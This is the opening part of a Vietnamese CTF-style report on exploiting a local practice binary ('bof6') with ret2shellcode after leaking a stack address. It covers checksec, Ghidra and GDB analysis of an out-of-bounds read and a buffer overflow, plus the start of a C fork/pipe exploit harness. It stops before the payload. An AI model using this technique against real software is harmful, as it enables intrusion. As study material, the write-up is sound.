---
Author: Trần Quang Hào
date: 1/1/2027
categories: ["Pwnable", "Reverse engineering"]
---

# Report : nghiên cứu bài ret2shellcode cần leak địa chỉ của ngăn xếp

**Mục lục**

- [1.Danh mục hình ảnh](#1danh-mục-hình-ảnh)
- [2.Lời nói đầu](#2lời-nói-đầu)
  - [2.1 Lý do lựa chọn đề tài](#21-lý-do-lựa-chọn-đề-tài)
  - [2.2 Vấn đề nghiên cứu](#22-vấn-đề-nghiên-cứu)
  - [2.3 Mục tiêu nghiên cứu](#23-mục-tiêu-nghiên-cứu)
  - [2.4 Phạm vi nghiên cứu](#24-phạm-vi-nghiên-cứu)
  - [2.5 Phương pháp nghiên cứu](#25-phương-pháp-nghiên-cứu)
  - [2.6 Môi trường thực nghiệm](#26-môi-trường-thực-nghiệm)
- [3.Tổng quan](#3tổng-quan)
  - [3.1 Ret2shellcode cần leak là gì?](#31-ret2shellcode-cần-leak-là-gì)
  - [3.2 Vì sao bài này lại cần đến việc leak địa chỉ của ngăn xếp?](#32-vì-sao-bài-này-lại-cần-đến-việc-leak-địa-chỉ-của-ngăn-xếp)
  - [3.3 Cấu trúc chuỗi của Ret2shellcode trong trường hợp này](#33-cấu-trúc-chuỗi-của-ret2shellcode-trong-trường-hợp-này)
  - [3.4 Ngăn xếp như thế nào khi cấu trúc ấy được thực thi?](#34-ngăn-xếp-như-thế-nào-khi-cấu-trúc-ấy-được-thực-thi)
- [4.Phân tích và lỗ hổng trong chương trình mục tiêu](#4phân-tích-và-lỗ-hổng-trong-chương-trình-mục-tiêu)
  - [4.1 Kiểm tra cơ chế bảo mật thông qua Checksec](#41-kiểm-tra-cơ-chế-bảo-mật-thông-qua-checksec)
  - [4.2 Tổng quan, khám phá sơ qua với decompiler Ghidra](#42-tổng-quan-khám-phá-sơ-qua-với-decompiler-ghidra)
  - [4.3 Phân tích động trên trình gỡ lỗi](#43-phân-tích-động-trên-trinh-go-loi)
    - [4.3.1 Kiểm thử lỗi rò rỉ bộ nhớ](#431-kiểm-thử-lỗi-rò-rỉ-bộ-nhớ)
    - [4.3.2 Kiểm thử lỗi tràn bộ đệm](#432-kiểm-thử-lỗi-tràn-bộ-đệm)
- [5.Gia công mã khai thác](#5gia-công-mã-khai-thác)
  - [5.1 Phân tích và gia công mô hình ngăn xếp](#51-phân-tích-và-gia-công-mô-hình-ngăn-xếp)
  - [5.2 Khởi tạo tiến trình con và bidirectional I/O](#52-khởi-tạo-tiến-trình-con-và-bidirectional-io)
  - [5.3 Cơ chế tự động điền tham số](#53-cơ-chế-tự-động-điền-tham-số)
  - [5.4 Cung cấp padding và lấy địa chỉ leak](#54-cung-cấp-padding-và-lấy-địa-chỉ-leak)
  - [5.5 Tính toán địa chỉ và gia công tải trọng khai thác](#55-tính-toán-địa-chỉ-và-gia-công-tải-trọng-khai-thác)
  - [5.6 Gửi payload và khởi tạo bidirectional I/O relay giao tiếp với chương trình mục tiêu](#56-gửi-payload-và-khởi-tạo-bidirectional-io-relay-giao-tiếp-với-chương-trình-mục-tiêu)
  - [5.7 Lắp ráp thành mã khai thác hoàn chỉnh](#57-lắp-ráp-thành-mã-khai-thác-hoàn-chỉnh)
- [6.Thực nghiệm và kiểm chứng](#6thực-nghiệm-và-kiểm-chứng)
  - [6.1 Mục tiêu kiểm chứng](#61-mục-tiêu-kiểm-chứng)
  - [6.2 Điều kiện và tiêu chí đánh giá](#62-điều-kiện-và-tiêu-chí-đánh-giá)
  - [6.3 Kết quả quan sát](#63-kết-quả-quan-sát)
  - [6.4 Đối chiếu với giả thuyết ban đầu](#64-đối-chiếu-với-giả-thuyết-ban-đầu)
  - [6.5 Sai lệch, giới hạn và khả năng tái lập](#65-sai-lệch-giới-hạn-và-khả-năng-tái-lập)
- [7.Tổng kết và kiến nghị](#7tổng-kết-và-kiến-nghị)
  - [7.1 Kết quả đạt được](#71-kết-quả-đạt-được)
  - [7.2 Nguyên nhân và tác động của lỗ hổng](#72-nguyên-nhân-và-tác-động-của-lỗ-hổng)
  - [7.3 Biện pháp khắc phục và phòng ngừa](#73-biện-pháp-khắc-phục-và-phòng-ngừa)
  - [7.4 Hạn chế của nghiên cứu](#74-hạn-chế-của-nghiên-cứu)
  - [7.5 Hướng nghiên cứu tiếp theo](#75-hướng-nghiên-cứu-tiếp-theo)
- [8.Tài liệu tham khảo](#8tài-liệu-tham-khảo)

---

<div align="center">
	<b>Bảng tra cứu thuật ngữ - viết tắt</b>

| Thuật ngữ/viết tắt | tên đầy đủ (tiếng anh) | dịch sang tiếng việt |
|:-|:-|:-|
| Ret2shellcode | Return to shellcode | chuyển luồng thực thi đến shellcode |
| GDB | GNU Debugger | Trình gỡ lỗi GNU |
| OOB | Out of bounds | ngoài giới hạn |
| ASCII | American Standard Code for Information Interchange | Chuẩn mã trao đổi thông tin Hoa Kỳ |
| I/O | Input/Output | Nhập/Xuất |
| ASLR | Address Space Layout Randomization | ngẫu nhiên hóa bố cục không gian địa chỉ |
| PIE | Position-Independent Executable | Tệp thực thi độc lập vị trí |
| FD | File Descriptor | Bộ mô tả tệp |
| SIGSEGV | Signal Segmentation Violation | Truy cập địa chỉ không hợp lệ |

</div>

---

## 1.Danh mục hình ảnh

- [Hình 4.1: kiểm tra cơ chế bảo mật trong chương trình thông qua Checksec](#hinh-4-1-kiemtracochebaomattrongchuongtrinhthongquachecksec)
- [Hình 4.2a: khám phá sơ qua với decompiler Ghidra](#hinh-4-2-khamphasoquavoidecompilerghidra)
- [Hình 4.2b: khám phá hàm `get_name()`](#hinh-4-2-khamphahamgetname)
- [Hình 4.2c: khám phá hàm `get_wish()`](#hinh-4-2-khamphahamgetwish)
- [Hình 4.3.1a: tạo điểm dừng tại system call `read()` của hàm `get_name()`](#hinh-431-break1)
- [Hình 4.3.1b: gửi chuỗi và theo dõi sự kiện rò rỉ](#hinh-431-send1)
- [Hình 4.3.1c: đọc sâu với lệnh `x/s` để phát hiện thông tin rò rỉ](#hinh-431-send2)
- [Hình 4.3.2a: tạo điểm dừng và chạy đến system call `read()` trong hàm `get_wish()`](#hinh-431-send3)
- [Hình 4.3.2b: truyền vào 544 byte ngẫu nhiên từ pwn cyclic](#hinh-431-send4)
- [Hình 5.3: khám phá đầu ra sau khi chương trình mục tiêu thực thi](#hinh-431-send5)
- [Hình 5.4a: cung cấp tải trọng gây rò rỉ lần 1](#hinh-431-send6)
- [Hình 5.4b: cung cấp tải trọng gây rò rỉ lần 2](#hinh-431-send7)
- [Hình 5.4c: phân tích ngăn xếp và tính toán số lượng cho tải trọng](#hinh-431-send8)
- [Hình 5.5a: mã định danh tiến trình sau khi chạy mã](#hinh-55-1)
- [Hình 5.5b: gỡ lỗi chương trình mục tiêu với mã định danh](#hinh-55-2)
- [Hình 5.5c: khoảnh khắc tình gỡ lỗi chuyển sang chương trình mới](#hinh-55-3)
- [Hình 5.5d: trình gỡ lỗi dừng tại `read()`](#hinh-55-4)
- [Hình 5.5e: chương trình đã bị rò rỉ dữ liệu](#hinh-55-5)
- [Hình 5.5f: tính khoảng cách tĩnh](#hinh-55-6)
- [Hình 6.3a: chạy mã khai thác đã được nhận tín hiệu stop](#hinh-63-1)
- [Hình 6.3b: khoảnh khắc chuyển sang chương trình mục tiêu](#hinh-63-2)
- [Hình 6.3c: thực thi qua hàm `read()` trong `get_wish()`](#hinh-63-3)
- [Hình 6.3d: kiểm chứng chuỗi ký tự với x/10i](#hinh-63-4c)
- [Hình 6.3e: thông tin tại mã khai thác](#hinh-63-4)
- [Hình 6.3f: hiệu giữa chuỗi rò rỉ và địa chỉ bộ đệm](#hinh-63-5)
- [Hình 6.3fa: kiểm chứng địa chỉ trả về](#hinh-63-6)
- [Hình 6.3fb: kiểm chứng shellcode](#hinh-63-7)
- [Hình 6.3fc: kiểm chứng cơ chế giao tiếp hai chiều](#hinh-63-8)

---

## 2.Lời nói đầu
### 2.1 Lý do lựa chọn đề tài

Việc nghiên cứu lỗ hổng bảo mật trong chương trình nhị phân đòi hỏi kiến thức về hệ thống máy tính và lập trình. Tuy nhiên, khả năng sử dụng công cụ không đồng nghĩa với việc hiểu được bản chất của một lỗ hổng. Giá trị của quá trình nghiên cứu nằm ở khả năng giải thích nguyên nhân, điều kiện phát sinh và tác động của lỗi trong môi trường thực thi cụ thể.

Tôi lựa chọn nghiên cứu trường hợp ret2shellcode có sử dụng thông tin rò rỉ địa chỉ ngăn xếp nhằm làm rõ mối liên hệ giữa lỗi lập trình, tổ chức bộ nhớ và các cơ chế bảo vệ chương trình. Trường hợp này cũng cho thấy vì sao việc đánh giá mức độ an toàn của một chương trình không thể chỉ dựa trên sự hiện diện của các cơ chế bảo vệ mà bỏ qua những lỗi tồn tại trong quá trình xử lý dữ liệu.

Thông qua báo cáo, tôi mong muốn kết nối kiến thức về lập trình C và hệ thống máy tính với quá trình phân tích chương trình nhị phân. Tài liệu hướng đến người học lập trình, người nghiên cứu hệ thống và người quan tâm đến an toàn phần mềm, với trọng tâm là giải thích nguyên nhân và tác động của lỗi dựa trên bằng chứng quan sát được.

### 2.2 Vấn đề nghiên cứu

Trong quá trình phân tích một chương trình nhị phân, việc nhận diện một hành vi bất thường chưa đủ để kết luận chính xác về nguyên nhân và điều kiện xuất hiện của hành vi đó. Vấn đề đặt ra là làm thế nào để liên kết mã nguồn, mã máy và trạng thái thực thi của chương trình thành một lập luận có thể kiểm chứng.

Trên cơ sở đó, báo cáo tập trung trả lời câu hỏi: Làm thế nào để sử dụng bằng chứng thu thập được trong quá trình phân tích tĩnh và phân tích động nhằm giải thích chính xác hành vi của chương trình, đồng thời xác định giới hạn của từng kết luận?

### 2.3 Mục tiêu nghiên cứu

Mục tiêu tổng quát của đề tài là xây dựng một báo cáo phân tích chương trình nhị phân có hệ thống, trong đó các nhận định kỹ thuật được giải thích và đối chiếu với bằng chứng thực nghiệm. Các mục tiêu cụ thể bao gồm:
+ Mô tả cấu trúc và luồng thực thi của chương trình trong phạm vi khảo sát.
+ Làm rõ mối quan hệ giữa mã nguồn, mã máy và trạng thái thực thi.
+ Phân biệt thông tin quan sát trực tiếp với giả thuyết và kết luận được suy ra từ thông tin đó.
+ Đánh giá giới hạn của các kết luận dựa trên điều kiện và môi trường thực nghiệm.
+ Hệ thống hóa kết quả thành tài liệu có thể được đọc, đối chiếu và đánh giá độc lập.

### 2.4 Phạm vi nghiên cứu

Báo cáo giới hạn đối tượng khảo sát trong một chương trình nhị phân cụ thể thuộc môi trường thực hành cục bộ. Nội dung tập trung vào cấu trúc chương trình, luồng điều khiển, trạng thái thực thi và sự tương ứng giữa mã nguồn với mã máy.

Các kết quả được trình bày trong báo cáo chỉ áp dụng trực tiếp cho phiên bản chương trình và môi trường đã khảo sát. Báo cáo không mặc nhiên khái quát kết quả sang các kiến trúc, hệ điều hành hoặc cấu hình khác khi chưa có bằng chứng đối chiếu.

Đề tài không nhằm xây dựng một hệ thống phân loại toàn diện các dạng lỗ hổng hay đánh giá mức độ an toàn của những hệ thống ngoài phạm vi thực nghiệm.

### 2.5 Phương pháp nghiên cứu

Đề tài sử dụng phương pháp nghiên cứu tài liệu kết hợp với phân tích chương trình và đối chiếu thực nghiệm.
- **Nghiên cứu tài liệu:** Tổng hợp các khái niệm liên quan đến cấu trúc chương trình nhị phân, kiến trúc máy tính và cơ chế thực thi chương trình từ tài liệu kỹ thuật.
- **Phân tích tĩnh:** Khảo sát cấu trúc và luồng điều khiển của chương trình mà không dựa vào việc quan sát trạng thái thực thi tại thời điểm khảo sát.
- **Phân tích động:** Quan sát trạng thái thực tế của chương trình trong môi trường thực nghiệm được kiểm soát.
- **Đối chiếu và đánh giá:** So sánh kết quả từ các nguồn quan sát, kiểm tra những điểm không nhất quán và xác định mức độ chắc chắn của từng kết luận.

Các nhận định chưa có đủ bằng chứng được trình bày dưới dạng giả thuyết thay vì kết luận đã được xác nhận.

### 2.6 Môi trường thực nghiệm

Tôi đã thực hiện khai thác và phân tích bài nhị phân này trong môi trường:

| Môi trường | Phiên bản |
|:-|:-|
| Architecture | `x86-64` |
| Operating System | Arch Linux |
| Kernel | `Linux version 7.3.6-arch1-1 (linux@archlinux) (gcc (GCC) 16.2.1 20260810, GNU ld (GNU Binutils) 2.47) #1 SMP PREEMPT_DYNAMIC Tue, 24 Nov 2026 04:08:01 +0000` |
| Debugger | `GNU gdb (GDB) 18.1` và `Pwndbg: 2026.02.18 build: 80b8096ee (Linux), Python: 3.14.10 (main, Nov 4 2026, 18:21:50) [GCC 16.2.1 20260810]` |
| Disassembler | `Ghidra version 12.2, java version 27.0.1.1` |
| Binary Format | ELF64 |
| Compiler | `GCC: (Ubuntu 9.4.0-1ubuntu1~20.04.1) 9.4.0` (Thận trọng) |
| Ngày biên dịch | Không xác định |
| Security Analysis | `checksec version 3.2.0 (Built on 2026-06-21T19:27:36Z from Git SHA c8afc72)` |
| Target Binary | `bof6` |
| Sha256sum | `18b9df99c62d06b4ada38ca9b0ca67cff1b7b6a42a19e7539868fdc95d050720` |

> Các công cụ và kernel được sử dụng là phiên bản tại thời điểm thực hiện (tháng 12/2026).

các thông tin không xác định, tôi đã tải bài nhị phân trên mạng và không rõ mã nguồn và trình biên dịch tại đó như thế nào. Các thông tin đã được liệt kê chính là môi trường đã giải bài nhị phân ấy. Lưu ý, Compiler là phiên bản được đọc tại `readelf -n` dump từ section `.comment`, nơi GCC, Clang hoặc Rustc thường ghi chuỗi phiên bản.

---

## 3.Tổng quan
### 3.1 Ret2shellcode cần leak là gì?

Ret2shellcode cần leak trong trường hợp này là việc dựa vào lỗ hổng làm rò rỉ địa chỉ của ngăn xếp (stack) bên trong chương trình nhị phân kết hợp với lỗi tràn bộ đệm để cung cấp shellcode thực thi trong ngăn xếp ấy.

### 3.2 Vì sao bài này lại cần đến việc leak địa chỉ của ngăn xếp?

Giả thuyết là vì cơ chế làm rối địa chỉ. Cụ thể, do các con trỏ/thanh ghi CPU trỏ tới vùng nhớ (ngăn xếp, heap, thư viện, binary) nên chúng sẽ bị làm rối địa chỉ bởi cơ chế ASLR trên linux. Do đó, dù lỗ hổng tràn bộ đệm cho phép điều khiển luồng thực thi, song sự hiện diện của cơ chế này khiến địa chỉ đích không thể được xác định trước nếu thiếu thông tin rò rỉ từ ngăn xếp. Tôi sẽ phân tích sâu hơn để đối chiếu với điều này tại các chương sau.

### 3.3 Cấu trúc chuỗi của Ret2shellcode trong trường hợp này

Cấu trúc của Ret2shellcode là đưa shellcode vào đầu tiên của chuỗi, kế tiếp là padding, cuối cùng là địa chỉ trỏ đến shellcode ấy (trong trường hợp này, địa chỉ đã được tính lại sau khi leak):

```
┌───────────┬─────────┬──────────────────────────────┐
│ Shellcode │ Padding │ Virtual address to shellcode │
└───────────┴─────────┴──────────────────────────────┘
```

cơ chế này cho mục đích cấp shellcode lên một vùng nhớ, padding làm tràn bộ đệm (buffer) rồi đến địa chỉ trả về (return address) của khung ngăn xếp (stack layout/stack frame) và truy cập địa chỉ đã được tính trỏ đến shellcode rồi thực thi.

### 3.4 Ngăn xếp như thế nào khi cấu trúc ấy được thực thi?

sau khi cấu trúc được thực thi, minh họa nó sẽ như sau:

```
         ┌────────────────┐
RBP+8    │ Return address │  <──╮ (địa chỉ của vùng bộ nhớ đã leak
         ├────────────────┤     │  và tính toán trỏ đến shellcode)
RBP      │    Saved RBP   │     │
         ├────────────────┤     │ (Padding đến return address)
RBP-8    │     Canary     │     │ (không phải lúc nào cũng có)
         ├────────────────┤     │
RBP-16   │    Variables   │  ───╯
         │    buffer      │ <──── Shellcode sẽ được lưu ở đây
         └────────────────┘        kể từ địa chỉ của bộ đệm cao
                                   dần tùy vào độ dài của shellcode.
```

như thế, khi cấu trúc được thực thi, chương trình sẽ gọi vào địa chỉ trỏ đến vùng chứa shellcode thông qua lỗi tràn bộ đệm.

---

## 4.Phân tích và lỗ hổng trong chương trình mục tiêu
### 4.1 Kiểm tra cơ chế bảo mật thông qua Checksec

Đầu tiên, tôi cần kiểm tra chương trình có những cơ chế bảo mật gì thông qua Checksec:

<a id="hinh-4-1-kiemtracochebaomattrongchuongtrinhthongquachecksec"></a>
<p align="center">
	<kbd>
	<img src="image/image0.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.1: kiểm tra cơ chế bảo mật trong chương trình thông qua Checksec.</b>
</p>

kết quả cho thấy:
+ `No canary found`: Tất cả hàm không có canary. Vì thế, khung ngăn xếp sẽ được padding để lấp đầy khoảng cách từ đầu bộ đệm tới Saved RBP và địa chỉ trả về.
+ `No PIE (0x400000)`: Cấu trúc nội bộ trong chương trình được biên dịch và thiết kế không tương thích để làm rối địa chỉ. Vậy nên, giả thuyết tại mục `3.2` có phần đúng, nhưng trường hợp này ASLR vẫn làm rối ngăn xếp/libc/mmap, còn No PIE chỉ giữ cố định địa chỉ base của binary.
+ `No Stripped`: Không xóa symbol sau khi biên dịch.
+ `NX unknown - GNU_STACK missing`: Cho phép thực thi trên ngăn xếp và thiếu `GNU_STACK` có thể dẫn đến hành vi mặc định tùy loader/kernel.

Như thế, khi biên dịch chương trình không có các cờ bảo vệ quan trọng cũng đồng nghĩa sự giảm đi đáng kể tính bảo mật của chương trình, tuy nhiên thiếu các cơ chế ấy không có nghĩa chương trình có lỗ hổng, điều này còn phụ thuộc vào tính lập trình của developer trước khi biên dịch. Nên tôi cần phân tích sâu vào các cơ chế bên trong nó tại mục `4.2`.

### 4.2 Tổng quan, khám phá sơ qua với decompiler Ghidra

Phần này, tôi sẽ xem sơ qua trước cách thức chương trình mục tiêu hoạt động thế nào, để định nghĩa lại và giúp các hướng đi khác trở nên ý nghĩa hơn:

<a id="hinh-4-2-khamphasoquavoidecompilerghidra"></a>
<p align="center">
	<kbd>
	<img src="image/image1.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.2a: khám phá sơ qua với decompiler Ghidra.</b>
</p>

Đầu tiên là hàm `init()`, có chức năng vùng nhớ đệm, tôi bỏ qua nó vì không phải mục tiêu chính. Kế tiếp là một vòng lặp vô hạn và tham số tùy chọn, nếu đúng `1` hoặc `2` thì gọi hàm tương ứng, không thì thoát vòng lặp lẫn chương trình. Tôi sẽ khám phá thêm bên trong hai hàm ấy là gì:

<table>
<tr>
<td>
<a id="hinh-4-2-khamphahamgetname"></a>

<p align="center">
	<kbd>
	<img src="image/image2.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.2b: khám phá hàm get_name().</b>
</p>
</td>
<td>
<a id="hinh-4-2-khamphahamgetwish"></a>

<p align="center">
	<kbd>
	<img src="image/image3.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.2c: khám phá hàm get_wish().</b>
</p>
</td>
</tr>
</table>

sau khi truy cập vào hai hàm lệnh, với `get_name()` tôi phát hiện có lỗi rò rỉ truy cập quá phần tử (OOB - out of bound) khi khai báo một mảng, cụ thể tại phần:

```c
char local_58 [80];
//... code
read(0,local_58,0x50); // 0x50 dịch ra cơ số 10 là 80.
printf("Hello %sI have a messange from santa:\n", local_58); //lỗi tại đây.
```

Hàm `read()` không tự động thêm ký tự kết thúc chuỗi khi đọc xong, khi vắng mặt nó - ký tự `%s` sẽ đọc vượt ranh giới của mảng và in dữ liệu trên ngăn xếp đến khi thấy một ký tự kết thúc hợp lệ, nhờ vấn đề ấy, mới có thể nội suy ra địa chỉ cho từng lần chạy. Tiếp theo, đến hàm `get_wish()` lại có thêm một lỗi tràn bộ đệm, cụ thể bên trong được cấp phát một vùng nhớ có giới hạn `512` byte, tuy nhiên khi dùng tính năng đọc thông qua system call `read()` lại cho phép cung cấp lên đến `0x220` tương đương `544` byte, khi không có cơ chế như canary/shadow stack - chuỗi nhập vào sẽ ghi đè các vùng nhớ trên ngăn xếp thông qua lỗi, nhờ đó mà có thể chiếm quyền điều khiển chương trình để truy cập các địa chỉ mong muốn.

Do đó tôi đã phát hiện hai lỗ hổng riêng lẻ tại mỗi hàm trong chương trình. Ngoài ra, kết hợp với các cơ chế bảo mật bị tắt nên sẽ tạo điều kiện tấn công tốt và dễ dàng hơn lại là một lỗ hổng lớn liền kề. Vậy nên, tổng quan sơ qua thì đây khả năng là một chương trình yêu cầu người dùng nhập vào tham số để tùy chọn/tên-tuổi bình thường và đầy rủi ro, nhưng để đảm bảo có cái nhìn sâu sắc hơn, tôi sẽ phân tích động hai lỗi này thông qua trình gỡ lỗi tại mục `4.3`.

### 4.3 Phân tích động trên trình gỡ lỗi
#### 4.3.1 Kiểm thử lỗi rò rỉ bộ nhớ

Phần này, tôi sẽ phân tích hàm `get_name()` về lỗi truy cập ngoài giới hạn cho mục đích xem cách nó leak địa chỉ ra như thế nào. Đầu tiên, tôi tạo điểm dừng tại instruction system call `read()` của nó, khi bảng chọn tham số hiện ra - hãy chọn `1`:

<a id="hinh-431-break1"></a>

<p align="center">
	<kbd>
	<img src="image/image4.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.3.1a: tạo điểm dừng tại system call read() của hàm get_name().</b>
</p>

kết quả trên cho thấy, trình gỡ lỗi đang dừng tại điểm dừng, có thể xem thêm backtrace dưới cùng để biết thêm về đường đi của chương trình (hiện tại nó đang ở hàm `get_name()`). Tiếp theo, tôi tiến hành `ni` cho nó được thực thi và thực hiện gửi một chuỗi vào để theo dõi sự kiện rò rỉ bộ nhớ, cụ thể sẽ gửi `1234567\n` (`\n` là xuống dòng sau khi enter, thường sẽ được gửi kèm):

<a id="hinh-431-send1"></a>

<p align="center">
	<kbd>
	<img src="image/image5.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.3.1b: gửi chuỗi và theo dõi sự kiện rò rỉ.</b>
</p>

dựa vào kết quả, tôi phân tích sau khi gửi một chuỗi, cả thanh ghi RSP lẫn RSI đều được thay đổi có giá trị là thứ vừa được đưa vào. Để ý kỹ:

```
     ('1234567\n')
───────────┴─────────────
0x a 37 36 35 34 33 32 31
   │           │  │  │  └───────── (mã ASCII của số 1)
   │           │  │  └──────────── (mã ASCII của số 2)
   │           │  └─────────────── (mã ASCII của số 3)
   │           └────────────────── (mã ASCII của số 4)
   │                               (tương tự với 35-36)
   │
   └────────────────────────────── (ASCII newline "\n")
```

thoáng qua chỉ là một chuỗi ASCII đọc từ little endian bình thường, nhưng điều gì xảy ra nếu tôi thực hiện đọc sâu hơn với lệnh `x/s`:

<a id="hinh-431-send2"></a>

<p align="center">
	<kbd>
	<img src="image/image6.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.3.1c: đọc sâu với lệnh x/s để phát hiện thông tin rò rỉ.</b>
</p>

kết quả cho thấy, có một ký tự `\a`[^bel] sau chuỗi được nhập vào, nó thuộc về vùng ngăn xếp có địa chỉ cao hơn một bậc, gọi là dữ liệu đã rò rỉ được từ lỗi truy cập ngoài giới hạn. Do đó, lại có một câu hỏi `"vì sao sau khi nhập vào, thanh ghi trong trường hợp này được cung cấp địa chỉ trỏ đến chuỗi ASCII ấy, nhưng khi trình gỡ lỗi hiện ra lại như thể không leak được gì?"`, câu trả lời được liệt kê rõ ràng như sau:
- **Thứ nhất:** tám byte đầu tiên được hiển thị trong phần thanh ghi không bao gồm byte tiếp theo. Thế nên `\a` vắng mặt ở tính năng chú thích thanh ghi trong trình gỡ lỗi không có nghĩa là byte tương ứng không nằm trong bộ nhớ.
- **Thứ hai:** `x/s` diễn giải dữ liệu tại địa chỉ được cung cấp như một chuỗi C kết thúc bằng byte null. Nghĩa là nó sẽ dịch cho đến khi gặp null-byte thì dừng.

Do đó, việc phát hiện các byte bị rò rỉ như `\a` thông qua `x/s` không bị hạn chế bởi quy tắc diễn giải, vì thế đọc được kỹ hơn là điều khá dễ hiểu. Vậy nên, phần này đã được làm rõ, hàm có lỗi truy cập ngoài giới hạn và làm rò rỉ được các giá trị tùy thuộc vào độ dài của payload cung cấp vào và có thể được tính toán để làm rò rỉ các giá trị mong muốn trong phạm vi giới hạn của vùng nhớ đệm bên trong nó. Tiếp theo tôi sẽ phân tích thêm lỗi tràn bộ đệm trong hàm `get_wish()` để xem hiện tượng có thể xảy ra tại tiểu mục `4.3.2`.

#### 4.3.2 Kiểm thử lỗi tràn bộ đệm

Phần này sẽ phân tích lỗi tràn bộ đệm trong hàm `get_wish()`, đầu tiên tôi sẽ tạo một điểm dừng tại system call `read()` và chạy đến đó, khi bảng chọn tham số hiện ra - hãy chọn `2`:

<a id="hinh-431-send3"></a>

<p align="center">
	<kbd>
	<img src="image/image7.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.3.2a: tạo điểm dừng và chạy đến system call read() trong hàm get_wish().</b>
</p>

kết quả cho thấy, trình gỡ lỗi đang dừng tại `read()` và nhìn kỹ nó cho phép đọc đến `0x220` tương ứng `544` byte mà vùng nhớ đệm tại hàm này chỉ `512` byte. Tôi sẽ tiếp tục thực thi hàm và dùng `pwn cyclic` để truyền vào `544` byte vào xem chuyện gì xảy ra:

<a id="hinh-431-send4"></a>

<p align="center">
	<kbd>
	<img src="image/image8.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 4.3.2b: truyền vào 544 byte ngẫu nhiên từ pwn cyclic.</b>
</p>

kết quả cho thấy, ba thanh ghi RSP,RSI,RBP đều bị ghi đè. Lý do khiến chương trình chưa crash là vì trình gỡ lỗi vẫn đang dừng tại lệnh `nop`, nên RIP vẫn chứa địa chỉ instruction hợp lệ. Như thế, đó là dấu hiệu của lỗi tràn bộ đệm có trong hàm. Phần tiếp theo tôi cần phải phân tích ngăn xếp để tìm ra con đường khai thác hợp lý nhất trước khi tạo mã, sẽ được trình bày tại chương `5`.

## 5.Gia công mã khai thác
### 5.1 Phân tích và gia công mô hình ngăn xếp

Nối tiếp tiểu mục trước, sau khi biết được hai lỗi bảo mật tồn tại trong chương trình (tràn bộ đệm, truy cập ngoài giới hạn) kèm theo các kết quả đầu ra tại [hình 4.3.1b](#hinh-431-send1), [hình 4.3.1c](#hinh-431-send2), [hình 4.3.2b](#hinh-431-send4) thông qua việc kiểm chứng bằng trình gỡ lỗi, tôi ghi nhận hiện tượng và sự thay đổi ngăn xếp chịu ảnh hưởng tác động của dữ liệu đầu vào. Do đó, phần này sẽ phân tích và vẽ nên sơ đồ ngăn xếp minh họa cho mục đích xác định hướng đi trước khi gia công mã khai thác. Dựa vào các dữ liệu, tôi cho sơ đồ sau:

```
        ┌──────────────────┐      ┌────────────────────┐
RBP+8   |   Return address | ---> |  address shellcode | <-- địa chỉ đã được tính sau khi
        |                  |      |                    |     có dữ liệu rò rỉ từ ngăn xếp 
        ├──────────────────┤      ├────────────────────┤
RBP     |    Saved RBP     | ---> |  'AAAAAAAAAAAAAAA' |
        ├──────────────────┤      ├────────────────────┤
RBP-8   |     Padding      | ---> |  'AAAAAAAAAAAAAAA' | <-- Do chương trình không có canary
        ├──────────────────┤      ├────────────────────┤     nên sẽ padding đến Return address
RBP-16  | Local Valriables | ---> |  'AAAAAAAAAAAAAAA' |
        | Buffer           |      |  shellcode address |
        └──────────────────┘      └────────────────────┘
```

như thế, tôi đã hoàn tất xây dựng mô hình. Kế tiếp, cần phải vận dụng nó với chương trình khai thác thật, để làm được điều đó thì cần phải khởi chạy mục tiêu, vì thế tôi sẽ xây dựng cơ chế ấy tại mục `5.2`.

### 5.2 Khởi tạo tiến trình con và bidirectional I/O

Nối tiếp mục trước, sau khi vẽ nên sơ đồ ngăn xếp và tìm được hướng đi. Tôi sẽ triển khai nó thành một phần cơ chế trong chương trình khai thác, mở đầu là cơ chế khởi tạo tiến trình con và giao tiếp hai chiều, bởi vì khi thực hiện khai thác một chương trình, đặc biệt để lấy quyền truy cập lệnh, cần có hai đầu giao tiếp (gửi đi yêu cầu và nhận lại kết quả), nếu không thì chỉ có thể thực thi được đoạn shellcode nhưng không thể điều khiển lẫn tăng tối đa cơ hội kiểm soát khi đã khai thác thành công, nên việc khởi tạo cơ chế này ngay khi mở đầu là điều vô cùng quan trọng và cần thiết.

Để thực hiện được nó, tôi sẽ khởi tạo trước tiến trình để chạy chương trình mục tiêu, thành lập đường ống bởi system call `pipe()` cho giao tiếp hai chiều:

```c
	int pipe_to_child[2]; //khởi tạo hai ống pipe.
	int pipe_to_parent[2];

	pipe(pipe_to_child);
	pipe(pipe_to_parent);

	pid_t process = fork(); //khởi tạo tiến trình.
	printf("[+] Process %d has been created\n", process);

	if(process == 0){
		//child
		close(pipe_to_child[1]);
		close(pipe_to_parent[0]);

		dup2(pipe_to_child[0], 0);
		dup2(pipe_to_parent[1], 1);

		close(pipe_to_child[0]);
		close(pipe_to_parent[1]);

		execl("./bof6", "./bof6", (char*)NULL);
	}

	close(pipe_to_child[0]);
	close(pipe_to_parent[1]);

	printf("[*] PID process: %d\n", process);
```

dựa vào đoạn mã trên, khi hai ống truyền `pipe()` được khởi tạo thì sẽ làm hai cầu nối giữa tiến trình cha và con, nhờ hai cầu nối này mới có thể di chuyển dữ liệu giữa hai chương trình, vì thế góp phần quan trọng cho việc xây dựng các cơ chế tại các mục sau. Vì thế phần mở đầu đã hoàn tất, tiếp theo tôi sẽ xây dựng cơ chế tự động điền tham số tại mục `5.3`.

### 5.3 Cơ chế tự động điền tham số

Nối tiếp mục trước, khi đã khởi tạo tiến trình con, tôi cần biết khi chương trình mục tiêu được thực thi nó sẽ trả về gì, để kiểm chứng điều đó tôi phải khởi chạy chúng trước để khám phá thêm:

> ./bof6

<a id="hinh-431-send5"></a>

<p align="center">
	<kbd>
	<img src="image/image9.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.3: khám phá đầu ra sau khi chương trình mục tiêu thực thi.</b>
</p>

